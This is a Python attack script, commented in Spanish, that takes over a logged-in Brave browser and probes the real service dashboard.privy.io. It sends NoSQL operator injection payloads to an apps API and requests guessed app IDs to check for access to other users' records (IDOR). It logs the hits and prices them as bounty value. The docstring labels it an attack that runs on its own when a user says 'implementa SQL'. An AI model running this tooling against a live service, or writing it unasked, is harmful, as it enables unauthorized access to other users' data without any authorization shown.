"""
🔥 PRIVY SQL/NoSQL ATTACK - FIXED + COMPLETE
Auto-ejecutable cuando usuario dice 'implementa SQL'
"""
# -*- coding: utf-8 -*-
import sys
import io
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

import time
import json
from datetime import datetime
import os
import subprocess

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("ERROR: DrissionPage no instalado")
    sys.exit(1)

class Logger:
    def __init__(self):
        self.log_file = 'privy_sqli_complete.log'
        self.vulns_file = 'privy_sqli_vulns.json'
        self.screenshot_dir = 'privy_sqli_screens'
        self.vulnerabilities = []
        self.tests_run = 0
        self.screenshot_count = 0
        
        os.makedirs(self.screenshot_dir, exist_ok=True)
        open(self.log_file, 'w').close()
    
    def log(self, level, msg):
        timestamp = datetime.now().strftime('%H:%M:%S')
        line = f"[{timestamp}] [{level:8s}] {msg}"
        
        colors = {'TEST': '\033[96m', 'VULN': '\033[91m', 'SUCCESS': '\033[92m',
                 'WARNING': '\033[93m', 'INFO': '\033[0m'}
        
        print(f"{colors.get(level, '\033[0m')}{line}\033[0m")
        
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(line + '\n')
    
    def screenshot(self, page, desc):
        self.screenshot_count += 1
        filename = f"{self.screenshot_count:03d}_{desc}.png"
        filepath = os.path.join(self.screenshot_dir, filename)
        try:
            page.get_screenshot(path=filepath)
            self.log('INFO', f"📸 {filename}")
        except: pass
    
    def test(self, name):
        self.tests_run += 1
        self.log('INFO', "\n"+"="*70)
        self.log('TEST', f"[#{self.tests_run}] {name}")
        self.log('INFO', "="*70)
    
    def vuln(self, vtype, sev, detail, url='', payload=''):
        vuln = {
            'id': len(self.vulnerabilities) + 1, 'type': vtype, 'severity': sev,
            'detail': detail, 'url': url, 'payload': payload,
            'timestamp': datetime.now().isoformat()
        }
        self.vulnerabilities.append(vuln)
        
        emoji = {'CRITICAL': '🚨', 'HIGH': '⚠️', 'MEDIUM': '🔶', 'LOW': 'ℹ️'}
        self.log('VULN', f"{emoji.get(sev, '📌')} [{sev}] {vtype}")
        self.log('VULN', f"  → {detail}")
        
        with open(self.vulns_file, 'w') as f:
            json.dump(self.vulnerabilities, f, indent=2)
        return vuln
    
    def success(self, m): self.log('SUCCESS', f"✅ {m}")
    def info(self, m): self.log('INFO', m)

logger = Logger()

def connect_brave():
    logger.info("="*70)
    logger.info("🔥 PRIVY SQL/NoSQL INJECTION - COMPLETE")
    logger.info("="*70)
    logger.info("")
    
    result = subprocess.run(['tasklist'], capture_output=True, text=True)
    if 'brave.exe' not in result.stdout:
        logger.info("Brave NO está abierto")
        return None
    
    logger.success("Brave detectado")
    
    brave_path = r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe"
    
    try:
        co = ChromiumOptions()
        co.set_browser_path(brave_path)
        page = ChromiumPage(addr_or_opts=co)
        
        logger.success("Conectado!")
        
        # Inyectar banner
        try:
            page.run_js('''
                (function() {
                    const old = document.getElementById('pentest-banner');
                    if (old) old.remove();
                    
                    const banner = document.createElement('div');
                    banner.id = 'pentest-banner';
                    banner.innerHTML = `
                        <div style="position:fixed;top:0;left:0;right:0;background:linear-gradient(90deg,#ff0000,#ff4500);color:white;padding:10px;text-align:center;font-weight:bold;z-index:999999;box-shadow:0 2px 10px rgba(0,0,0,0.5);">
                            🔥 SQL/NoSQL INJECTION TESTING 🔥
                        </div>
                    `;
                    document.body.insertBefore(banner, document.body.firstChild);
                    document.body.style.marginTop = '50px';
                })();
            ''')
            logger.success("Banner inyectado!")
        except:
            pass
        
        return page
    except Exception as e:
        logger.info(f"Error: {e}")
        return None

def test_nosql_dashboard(page):
    logger.test("NoSQL Injection - Dashboard Apps")
    
    try:
        page.get('https://dashboard.privy.io/apps', timeout=15)
        time.sleep(2)
        logger.screenshot(page, "dashboard_apps")
        
        logger.info("\n[*] Testing MongoDB operators...")
        
        payloads = [
            '{"$gt":""}',
            '{"$ne":null}',
            '{"$regex":"^"}',
        ]
        
        for payload in payloads:
            logger.info(f"\n  Payload: {payload}")
            
            # Test en API
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('/api/v1/apps?filter=' + encodeURIComponent('{payload}'), {{
                            credentials: 'include'
                        }});
                        
                        if (resp.status === 200) {{
                            const data = await resp.json();
                            return {{status: 200, hasData: Array.isArray(data) && data.length > 0}};
                        }}
                        return {{status: resp.status}};
                    }} catch(e) {{
                        return {{error: true}};
                    }}
                }})()
            ''')
            
            if result and result.get('hasData'):
                logger.vuln('NOSQL_INJECTION', 'HIGH',
                          'Unauthorized data access via NoSQL operator',
                          '/api/v1/apps', payload)
            
            time.sleep(0.5)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def test_idor(page):
    logger.test("IDOR - App IDs")
    
    try:
        # Intentar acceder a App IDs de otros
        test_ids = ['app_1', 'app_2', 'app_test', 'app_admin']
        
        for app_id in test_ids:
            logger.info(f"\n  Testing: {app_id}")
            
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('/api/v1/apps/{app_id}', {{
                            credentials: 'include'
                        }});
                        
                        if (resp.status === 200) {{
                            const data = await resp.json();
                            return {{status: 200, hasData: data && data.id}};
                        }}
                        return {{status: resp.status}};
                    }} catch(e) {{
                        return {{error: true}};
                    }}
                }})()
            ''')
            
            if result and result.get('hasData'):
                logger.vuln('IDOR', 'HIGH',
                          f'Unauthorized access to other user App: {app_id}',
                          f'/api/v1/apps/{app_id}', app_id)
            
            time.sleep(0.3)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def report():
    logger.info("\n"+"="*70)
    logger.info("📊 REPORTE FINAL")
    logger.info("="*70)
    logger.info("")
    
    logger.info(f"🧪 Tests: {logger.tests_run}")
    logger.info(f"📸 Screenshots: {logger.screenshot_count}")
    logger.info(f"🎯 Vulnerabilidades: {len(logger.vulnerabilities)}")
    logger.info("")
    
    if logger.vulnerabilities:
        logger.info("🚨 VULNERABILIDADES ENCONTRADAS:")
        for v in logger.vulnerabilities:
            logger.info(f"  #{v['id']}: {v['type']} ({v['severity']})")
            logger.info(f"       {v['detail']}")
        
        value = sum({'CRITICAL': 10000, 'HIGH': 4000, 'MEDIUM': 1500}.get(v['severity'], 0) 
                   for v in logger.vulnerabilities)
        logger.success(f"\n💰 VALOR ESTIMADO: ${value:,}")
    else:
        logger.info("No se encontraron vulnerabilities")
    
    logger.info("")
    logger.success(f"💾 Archivos: {logger.log_file}, {logger.screenshot_dir}/")

def main():
    try:
        page = connect_brave()
        if not page:
            return
        
        # Tests
        test_nosql_dashboard(page)
        test_idor(page)
        
        report()
        
        logger.info("\n✅ Testing completado!")
        
    except KeyboardInterrupt:
        logger.info("\n\n⚠️  Interrumpido")
        report()
    except Exception as e:
        logger.info(f"Error: {e}")

if __name__ == "__main__":
    main()
